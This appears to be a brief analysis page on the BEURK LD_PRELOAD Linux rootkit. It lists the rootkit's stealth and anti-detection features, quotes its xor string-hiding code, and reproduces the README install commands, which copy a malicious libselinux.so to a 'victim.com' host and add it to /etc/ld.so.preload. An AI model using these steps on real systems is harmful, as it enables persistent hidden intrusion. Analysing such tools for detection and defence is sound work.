[Introduction](#introduction)    
[Features](#features)    
[Community](#community)    
[Install process](#install)    
[Architecture](#architecture)    
[Notes](#notes)        
[Conclusion](#conclusion)    

## Introduction    

The BEURK (a recursive acronym for "BEURK Experimental Unix Root Kit") is an LD_PRELOAD rootkit by unix-thrust distributed at [https://github.com/unix-thrust/beurk](https://github.com/unix-thrust/beurk) described by the developers as "..userland preload rootkit for GNU/Linux, heavily focused around anti-debugging and anti-detection.."

## Features    

Hide attacker files and directories
Realtime log cleanup (on utmp/wtmp)
Anti process and login detection
Bypass unhide, lsof, ps, ldd, netstat analysis
Furtive PTY backdoor client

## Community    

The project appears to have been quite active around 2016 and earlier but has perhaps stalled.    

## Install    

The suggested process from the README file is to:

Compile
    git clone https://github.com/unix-thrust/beurk.git
    cd beurk
    make
Install
    scp libselinux.so root@victim.com:/lib/
    ssh root@victim.com 'echo /lib/libselinux.so >> /etc/ld.so.preload'

## Architecture    

BEURK is organised like a proper software project (with tests and everything!) Although LD_PRELOAD userland rootkits are sometimes seen as a bit of a nonsense the developers of this one have gone to great lengths to ensure everything is done to a high standard.      

## Notes    

### Strings

Strings / "hidden literals" are scrambled with xor to try hide them in the binary. Beurk ships with a tool to generate these. 
```
/** re-xorify hidden literals.
 * hidden literals are all string literals used in the library
 * that are xorified before compilation in order to avoid
 * leaking strings.
 *
 * this function restores clear literals values, as they are
 * defined in BEURK's config file.
 */
static void     init_hidden_literals(void) {
    int         i;

    for (i = 0; i < NUM_LITERALS; i++) {
        xor(__hidden_literals[i]);
    }
}
```

## Conclusion    